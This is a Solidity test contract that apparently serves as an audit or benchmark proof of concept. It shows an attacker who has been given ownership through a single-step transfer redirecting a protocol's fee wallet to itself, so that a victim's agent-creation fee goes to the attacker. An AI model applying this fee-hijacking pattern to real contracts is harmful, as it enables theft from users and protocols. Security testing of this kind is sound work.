// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9108_L09b1b2_r3 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);
        _impact("cond_admin_action", 1);
        _impact("attacker_gain", 100e18);
        _impact("protocol_loss", 100e18);

        address attacker = address(0xBAD);
        address victim = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);
        _protocol(FEE_WALLET);

        _setupPayment();
        _fundVictim(victim);

        // Owner mistakenly transfers ownership to attacker (single-step, no acceptance)
        blueprint.transferOwnership(attacker);
        assertEq(blueprint.owner(), attacker, "attacker not owner");

        // Attacker, now owner, redirects the fee collection wallet
        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);

        // Victim creates an agent, paying the fee to the attacker
        bytes32 pid = keccak256("exploit_pid");
        vm.prank(victim);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not receive fee");
        assertEq(mockToken.balanceOf(FEE_WALLET), 0, "protocol still received fee");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
